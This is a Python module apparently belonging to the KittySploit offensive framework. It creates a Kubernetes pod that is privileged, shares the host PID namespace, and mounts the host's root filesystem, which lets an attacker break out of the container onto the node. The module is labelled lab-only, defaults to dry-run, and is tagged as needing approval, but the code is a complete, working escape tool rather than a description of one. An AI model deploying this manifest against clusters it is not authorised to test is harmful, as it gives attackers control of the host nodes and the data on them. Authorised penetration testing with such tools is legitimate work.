#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Lab-only privileged pod manifest for escape-path validation."""

from kittysploit import *
from lib.protocols.kubernetes.kubernetes_session_mixin import KubernetesSessionMixin
import json


class Module(Post, KubernetesSessionMixin):
    __info__ = {
        "name": "Kubernetes Privileged Pod Spawn",
        "description": (
            "Create a privileged hostPath pod for controlled cluster breakout testing. "
            "Defaults to dry-run manifest only."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.KUBERNETES,
        "tags": ["kubernetes", "privileged", "escape", "manage", "post"],
        "agent": {
            "risk": "critical",
            "approval_required": True,
            "effects": ["container_escape"],
        },
    }

    name = OptString("kittysploit-priv-probe", "Pod name", False)
    namespace = OptString("", "Namespace (empty = session default)", False)
    image = OptString("busybox:1.36", "Container image", False)
    host_path = OptString("/", "hostPath mount (lab only)", False)
    dry_run = OptBool(True, "Only print manifest, do not create", False)

    def run(self):
        client = self.open_kubernetes()
        ns = self.k8s_namespace(str(self.namespace or ""))
        pod_name = str(self.name or "kittysploit-priv-probe").strip()
        image = str(self.image or "busybox:1.36").strip()
        mount = str(self.host_path or "/").strip()

        body = {
            "apiVersion": "v1",
            "kind": "Pod",
            "metadata": {"name": pod_name, "namespace": ns},
            "spec": {
                "hostPID": True,
                "containers": [
                    {
                        "name": "probe",
                        "image": image,
                        "command": ["/bin/sh", "-c", "sleep 3600"],
                        "securityContext": {"privileged": True},
                        "volumeMounts": [{"name": "host", "mountPath": "/host"}],
                    }
                ],
                "volumes": [
                    {
                        "name": "host",
                        "hostPath": {"path": mount, "type": "Directory"},
                    }
                ],
                "restartPolicy": "Never",
            },
        }

        print_info("=" * 80)
        print_status(f"Privileged pod manifest ({ns}/{pod_name})")
        print_info(json.dumps(body, indent=2)[:3500])

        if self.dry_run:
            print_warning("dry_run enabled — not creating pod")
            return True

        path = f"/api/v1/namespaces/{ns}/pods"
        result = client.post(path, json_body=body)
        if not result.ok:
            print_error(result.error or f"HTTP {result.status_code}")
            return False
        print_success(f"Pod {pod_name} created in {ns}")
        return True